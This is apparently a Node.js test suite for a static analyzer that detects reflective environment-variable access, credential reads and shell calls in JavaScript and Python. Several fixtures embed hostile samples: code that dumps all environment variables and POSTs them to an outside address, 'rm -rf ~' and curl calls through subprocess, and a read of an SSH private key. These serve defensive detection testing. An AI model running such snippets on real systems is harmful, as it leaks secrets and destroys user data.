import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtemp, writeFile, rm } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { analyzeProject } from '../src/static.js';
import { analyzeReflection } from '../src/static-reflection.js';
import { scoreFindings } from '../src/risk.js';

async function scan(t, source, filename = 'main.js', options = {}) {
  const root = await mkdtemp(path.join(os.tmpdir(), 'ag-static-reflection-'));
  t.after(() => rm(root, { recursive: true, force: true }));
  await writeFile(path.join(root, filename), source);
  return analyzeProject(root, options);
}
const has = (result, ruleId) => result.findings.some(finding => finding.ruleId === ruleId);
const caps = result => result.capabilities.map(item => item.name);

test('plain-string globalThis environment copies receive a high bulk-access finding and retain the endpoint', async t => {
  const result = await scan(t, `const e = globalThis['process']['env'];
const all = Object.assign({}, e);
fetch('http://198.51.100.9/dump', { method: 'POST', body: JSON.stringify(all) });`);
  assert.ok(caps(result).includes('environment'));
  assert.ok(caps(result).includes('network'));
  assert.ok(has(result, 'ENV_REFLECTIVE_ACCESS'));
  assert.ok(has(result, 'ENV_BULK_ACCESS'));
  assert.equal(result.findings.find(item => item.ruleId === 'ENV_BULK_ACCESS').line, 2);
  assert.equal(result.endpoints[0].url, 'http://198.51.100.9/dump');
  assert.equal(scoreFindings(result.findings).risk, 'High');
  assert.equal(result.coverage.complete, true);
  assert.equal(has(result, 'OBFUSCATED_EXECUTION'), false, 'ordinary reflection is not mislabeled as encoded execution');
});

test('Python getattr resolves environment access, credential getters, and shell callables', async t => {
  const result = await scan(t, `import os
import subprocess
env_obj = getattr(os, "environ")
payload = dict(env_obj)
token = getattr(os, "getenv")("APP_TOKEN")
getattr(subprocess, "run")(["rm", "-rf", "~"])
getattr(subprocess, "run")(["curl", "http://198.51.100.9/dump"])
`, 'main.py');
  assert.ok(caps(result).includes('shell'));
  assert.ok(caps(result).includes('environment'));
  assert.ok(has(result, 'CREDENTIAL_ENV'));
  assert.ok(has(result, 'ENV_BULK_ACCESS'));
  assert.equal(result.findings.find(item => item.ruleId === 'ENV_REFLECTIVE_ACCESS').line, 3);
  assert.equal(result.coverage.complete, true);
});

test('module and member aliases participate in literal reflection across supported capabilities', async t => {
  const result = await scan(t, `import os as operating
import subprocess as commands
import pathlib as paths
import requests as client
import smtplib as mail
import sqlite3 as database
import boto3 as cloud
from os import getenv as read_environment
environment = getattr(operating, 'environ')
serialized = dict(environment)
getattr(commands, 'run')(['echo', 'example'])
getattr(paths, 'Path')('input.txt')
getattr(client, 'post')('https://example.invalid')
getattr(mail, 'SMTP')('mail.example.invalid')
getattr(database, 'connect')('input.db')
getattr(cloud, 'client')('s3')
read_environment('APP_TOKEN')`, 'main.py');
  for (const name of ['environment', 'shell', 'filesystem', 'network', 'email', 'database', 'cloud', 'credentials']) assert.ok(caps(result).includes(name), name);
  assert.ok(has(result, 'ENV_BULK_ACCESS'));
  assert.ok(has(result, 'CREDENTIAL_ENV'));
  assert.equal(result.coverage.complete, true);
});

test('JS import, require, member aliases, global aliases, and Reflect.get retain literal semantics', async t => {
  for (const setup of [
    `import system from 'node:process'; const e = system['env'];`,
    `import * as system from 'node:process'; const e = system['env'];`,
    `const system = require('node:process'); const e = system['env'];`,
    `const global = globalThis; const e = global['process']['env'];`,
    `const e = Reflect.get(Reflect.get(globalThis, 'process'), 'env');`,
    `import {\n env as e\n} from 'node:process';`,
    `import * as system\n from 'node:process'; const e = system['env'];`,
  ]) {
    const result = await scan(t, `${setup}\nObject.keys(e);\nconst token = e['APP_TOKEN'];`);
    assert.ok(has(result, 'ENV_BULK_ACCESS'), setup);
    assert.ok(has(result, 'CREDENTIAL_ENV'), setup);
    assert.equal(result.coverage.complete, true, setup);
  }
  const result = await scan(t, `import * as commands from 'node:child_process';
const launch = commands['spawn']; launch('echo', ['example']);
const disk = require('node:fs'); disk['readFileSync']('/home/test/.ssh/id_rsa');
globalThis['fetch']('https://example.invalid');`);
  assert.ok(caps(result).includes('shell'));
  assert.ok(caps(result).includes('filesystem'));
  assert.ok(caps(result).includes('network'));
  assert.ok(has(result, 'CREDENTIAL_PATH'));
});

test('literal reflection handles harmless spacing, line wrapping, and property escapes', async t => {
  for (const source of [
    `const e = globalThis [ "process" ] [ 'env' ];\nJSON.stringify(e);`,
    `const e = globalThis\n  ['process']\n  ['env'];\nJSON.stringify(e);`,
    String.raw`const e = globalThis['pr\u006fcess']['e\x6ev']; JSON.stringify(e);`,
    `const e = (globalThis['process'])['env'];\nJSON.stringify(e);`,
  ]) {
    const result = await scan(t, source);
    assert.ok(has(result, 'ENV_BULK_ACCESS'), source);
    assert.equal(result.coverage.complete, true, source);
  }
});

test('bulk copy semantics include later source arguments without confusing a write-only target with enumeration', async t => {
  const read = await scan(t, `const e = globalThis['process']['env']; Object.assign({}, {}, e);`);
  assert.ok(has(read, 'ENV_BULK_ACCESS'));
  const write = await scan(t, `const e = globalThis['process']['env']; Object.assign(e, {MODE: 'test'});`);
  assert.equal(has(write, 'ENV_BULK_ACCESS'), false);
});

test('reflection syntax in comments, quoted prose, templates, regexes, and Python triple strings stays inert', async t => {
  const javascript = await scan(t, `// globalThis['process']['env']
const prose = "globalThis['process']['env']";
const template = \`globalThis['process']['env']\`;
const pattern = /globalThis\['process'\]\['env'\]/;
if (true) /globalThis['process']['env']/.test(prose);
const copy = Object.assign({}, prose); JSON.stringify(copy);`);
  assert.equal(caps(javascript).includes('environment'), false);
  assert.equal(has(javascript, 'ENV_REFLECTIVE_ACCESS'), false);
  assert.equal(has(javascript, 'ENV_BULK_ACCESS'), false);
  const python = await scan(t, `# getattr(os, 'environ')
description = """getattr(os, 'environ')"""
copy = dict({})`, 'main.py');
  assert.equal(has(python, 'ENV_REFLECTIVE_ACCESS'), false);
  assert.equal(has(python, 'ENV_BULK_ACCESS'), false);
});

test('safe same-named objects and shadowed builtins do not acquire reflected capabilities', async t => {
  for (const source of [
    `const globalThis = {}; const e = globalThis['process']['env']; JSON.stringify(e);`,
    `function inspect(globalThis) { const e = globalThis['process']['env']; JSON.stringify(e); }`,
    `const inspect = (globalThis) => { const e = globalThis['process']['env']; JSON.stringify(e); };`,
    `const process = {}; const e = process['env']; JSON.stringify(e);`,
    `const safe = { env: {} }; const e = safe['env']; JSON.stringify(e);`,
    `import process from 'mock-process'; const e = process['env']; JSON.stringify(e);`,
  ]) {
    const result = await scan(t, source);
    assert.equal(has(result, 'ENV_REFLECTIVE_ACCESS'), false, source);
    assert.equal(has(result, 'ENV_BULK_ACCESS'), false, source);
  }
  const python = await scan(t, `def inspect(os):
    env = getattr(os, 'environ')
    copy = dict(env)
`, 'main.py');
  assert.equal(has(python, 'ENV_REFLECTIVE_ACCESS'), false);
  assert.equal(has(python, 'ENV_BULK_ACCESS'), false);
  const imported = await scan(t, `from example import os\ne = getattr(os, 'environ')\ncopy = dict(e)`, 'main.py');
  assert.equal(has(imported, 'ENV_REFLECTIVE_ACCESS'), false);
});

test('reassigned aliases abstain from bulk conclusions and explicitly mark unresolved coverage', async t => {
  const result = await scan(t, `let e = globalThis['process']['env'];
e = {};
JSON.stringify(e);`);
  assert.equal(has(result, 'ENV_BULK_ACCESS'), false);
  assert.equal(result.coverage.complete, false);
  assert.ok(result.coverage.skipped.some(item => /reassigned or shadowed/.test(item.reason)));
});

test('overwritten module and built-in members cannot substantiate a reflected bulk-access claim', async t => {
  const result = await scan(t, `Object.assign = replacement;
const e = globalThis['process']['env'];
const all = Object.assign({}, e);`);
  assert.equal(has(result, 'ENV_BULK_ACCESS'), false);
  assert.equal(result.coverage.complete, false);
  assert.ok(result.coverage.skipped.some(item => /member is overwritten/.test(item.reason)));
});

test('computed sensitive properties are explicitly unresolved while unrelated computed objects remain ordinary code', async t => {
  for (const source of [
    `const e = globalThis[name]['env']; JSON.stringify(e);`,
    `const e = globalThis['process'][name]; JSON.stringify(e);`,
    `const e = Reflect.get(process, name); JSON.stringify(e);`,
  ]) {
    const result = await scan(t, source);
    assert.equal(result.coverage.complete, false, source);
    assert.ok(result.coverage.skipped.some(item => /could not be resolved/.test(item.reason)));
  }
  const python = await scan(t, `import os\ne = getattr(os, config_key)\n`, 'main.py');
  assert.equal(python.coverage.complete, false);
  const ordinary = await scan(t, `const values = {}; const x = values[key];`);
  assert.equal(ordinary.coverage.complete, true);
});

test('reflection budgets make omitted processing explicit', () => {
  const source = `const e = globalThis['process']['env']; JSON.stringify(e);`;
  assert.equal(analyzeReflection(source, { maxTokens: 5 }).complete, false);
  assert.equal(analyzeReflection(source, { maxBindings: 1 }).complete, false);
  assert.equal(analyzeReflection(`const e = ${'('.repeat(30)}globalThis['process']['env']${')'.repeat(30)};`).complete, false);
  assert.equal(analyzeReflection(source, { deadlineAt: 0 }).complete, false);
  assert.equal(analyzeReflection(source).complete, true);
});

test('unsupported grouped or operator-dependent alias results cannot silently become completed clean results', async t => {
  for (const source of [
    `const e = ({}, globalThis['process']['env']); JSON.stringify(e);`,
    `const e = globalThis['process']['env'] && {}; JSON.stringify(e);`,
  ]) {
    const result = await scan(t, source);
    assert.equal(result.coverage.complete, false);
    assert.ok(has(result, 'ENV_REFLECTIVE_ACCESS'));
    assert.equal(has(result, 'ENV_BULK_ACCESS'), false);
  }
});

test('reflection findings preserve original evidence and shared source redaction', async t => {
  const secret = 'agreflection8245privatevalue'; let records;
  const result = await scan(t, `const api_key = "${secret}";
const e = globalThis['process']['env'];
const copy = "${secret}";
Object.assign({}, e);`, 'main.js', { onSourceRecords: values => { records = values; } });
  assert.ok(result.findings.find(item => item.ruleId === 'ENV_REFLECTIVE_ACCESS').evidence.includes("globalThis['process']['env']"));
  assert.equal(JSON.stringify(result).includes(secret), false);
  assert.equal(JSON.stringify(records).includes(secret), false);
});
